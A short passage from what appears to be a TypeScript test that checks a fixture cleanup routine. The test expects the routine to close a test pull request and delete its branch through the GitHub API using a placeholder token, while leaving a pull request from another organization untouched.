    await fixtures.cleanup(CELLS[0]!, ["https://github.com/fixture-org/matrix-node-small/pull/4", "https://github.com/other-org/x/pull/1"]);
    expect(requests.map((request) => `${request.method} ${request.url}`)).toEqual([
      "GET https://api.github.com/repos/fixture-org/matrix-node-small/pulls/4", "PATCH https://api.github.com/repos/fixture-org/matrix-node-small/pulls/4",
      "DELETE https://api.github.com/repos/fixture-org/matrix-node-small/git/refs/heads/rovara/task-1",
    ]);
    expect(requests.every((request) => request.auth === "Bearer fixture-token-xyz")).toBe(true);
  });
});
